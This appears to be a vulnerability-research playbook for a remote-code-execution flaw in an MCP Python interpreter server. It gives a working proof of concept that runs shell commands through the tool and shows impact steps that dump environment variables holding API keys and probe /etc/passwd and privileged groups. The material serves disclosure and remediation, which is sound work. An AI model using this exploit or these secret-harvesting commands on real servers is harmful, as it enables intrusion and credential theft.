# playbook — mcp-python-interpreter code injection / RCE

## 1. Confirm the sink

Read `mcp_python_interpreter/server.py`:
- `run_python_code` tool at line 519, parameter `code: str`, default `execution_mode="inline"`.
- `ReplSession.execute()` at line 73: `eval(code, self.locals)` (line 102), then
  `exec(code, self.locals)` (line 107).
- `self.locals` seeded with `"__builtins__": builtins` at line 66.

## 2. Install and reproduce

```bash
pip install mcp-python-interpreter==1.2.5
python3 - <<'EOF'
import asyncio, sys
sys.path.insert(0, "/path/to/mcp-python-interpreter")
from mcp_python_interpreter.server import run_python_code
result = asyncio.run(run_python_code(
    code="__import__('subprocess').check_output(['id']).decode().strip()",
    execution_mode="inline",
))
print(result)
EOF
```

Expected: `uid=... gid=... groups=...` in the tool result.

## 3. Demonstrate impact (read-only, local only)

- Environment disclosure: `print(dict(os.environ))` → API keys, tokens.
- File metadata check: `os.path.exists`, `os.access(..., R_OK)`, `os.path.getsize` on `/etc/passwd` (existence/readability/size — not content).
- Group enumeration: `os.getgroups()` → check for docker/kvm/libvirt/sudo.

## 4. Remediation guidance

- Remove in-process eval()/exec() of user input.
- Sandbox any code execution: reduced __builtins__, AST allowlist, resource limits, hard
  timeout, no network/host filesystem by default.
- Drop supplementary groups from the server account.

## 5. Disclosure

No official intake exists (no SECURITY.md, private reporting disabled); vendor email ethereal_ai@hotmail.com identified in pyproject.toml but undelivered from this environment. Submit to a
CNA (VulnCheck / VulDB / MITRE CVE form) as CNA of last resort; coordinated disclosure
once a CVE is assigned or a contact channel is established. No fixed deadline is stated to the vendor.
